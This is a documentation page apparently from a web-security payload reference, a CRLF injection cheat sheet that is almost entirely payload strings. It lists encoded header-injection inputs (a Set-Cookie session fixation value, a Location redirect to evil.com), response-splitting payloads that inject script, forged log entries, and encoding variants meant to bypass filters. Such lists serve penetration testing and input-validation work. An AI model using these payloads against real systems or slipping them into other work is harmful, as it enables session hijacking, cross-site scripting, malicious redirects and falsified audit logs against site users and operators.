---
title: "CRLF Injection Cheat Sheet: HTTP Response Splitting Payloads"
description: >-
  CRLF injection payloads for response header manipulation, HTTP response splitting, log poisoning and encoded newline validation.
icon: arrows-left-right-to-line
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# CRLF Injection

## CRLF Injection — Cheat Sheet

{% hint style="info" %}
**What is CRLF Injection?**

CRLF injection places carriage-return or line-feed characters into a value that later becomes a header or record separator. The effect depends on decoding and output handling; modern HTTP libraries often reject these characters before a response is sent.
{% endhint %}

<details open>

<summary>Header Injection</summary>

{% code title="Inject custom header" overflow="wrap" %}
```text
%0d%0aX-Injected: true
```
{% endcode %}

{% code title="Session fixation via Set-Cookie" overflow="wrap" %}
```text
%0d%0aSet-Cookie: session=attacker
```
{% endcode %}

{% code title="Redirect via Location header" overflow="wrap" %}
```text
%0d%0aLocation: https://evil.com
```
{% endcode %}

{% code title="LF-only header injection" overflow="wrap" %}
```text
%0aX-Forwarded-For: 127.0.0.1
```
{% endcode %}

{% code title="Raw CRLF (if unescaped)" overflow="wrap" %}
```text
\r\nX-Injected: true
```
{% endcode %}

</details>

<details open>

<summary>Response Splitting</summary>

{% code title="Full response body injection (XSS)" overflow="wrap" %}
```text
%0d%0a%0d%0a<html><script>alert(1)</script></html>
```
{% endcode %}

{% code title="Second response injection" overflow="wrap" %}
```text
%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0a%0d%0a<script>alert(1)</script>
```
{% endcode %}

</details>

<details open>

<summary>Log Poisoning</summary>

{% code title="Fake log entry injection" overflow="wrap" %}
```text
%0d%0a[INFO] Admin login successful
```
{% endcode %}

{% code title="Timestamped fake log entry" overflow="wrap" %}
```text
%0d%0a[2024-01-01] Authorized access granted
```
{% endcode %}

</details>

<details open>

<summary>Encoding Variations</summary>

{% code title="URL-encoded CRLF" overflow="wrap" %}
```text
%0d%0a
```
{% endcode %}

{% code title="URL-encoded LF only" overflow="wrap" %}
```text
%0a
```
{% endcode %}

{% code title="URL-encoded CR only" overflow="wrap" %}
```text
%0d
```
{% endcode %}

{% code title="Unicode CRLF bypass" overflow="wrap" %}
```text
%E5%98%8A%E5%98%8D
```
{% endcode %}

{% code title="Double-encoded LF" overflow="wrap" %}
```text
%25%30%61
```
{% endcode %}

{% code title="Partial double-encoding" overflow="wrap" %}
```text
%%0d0a
```
{% endcode %}

</details>
